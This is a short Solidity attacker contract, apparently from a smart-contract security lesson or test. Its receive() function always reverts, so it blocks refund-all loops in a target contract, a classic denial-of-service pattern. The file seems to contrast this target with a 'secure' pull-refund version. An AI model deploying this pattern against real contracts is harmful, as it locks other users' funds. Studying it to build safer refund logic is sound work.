// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IRefundAll {
    function invest() external payable;
}

interface ISecureRefund {
    function invest() external payable;
    function claimRefund() external;
}

contract RefundAttacker {
    function invest(address target) external payable {
        IRefundAll(target).invest{value: msg.value}();
    }

    function claim(address target) external {
        ISecureRefund(target).claimRefund();
    }

    // Refuse volontairement tous les remboursements.
    receive() external payable {
        revert("Je refuse le remboursement");
    }
}
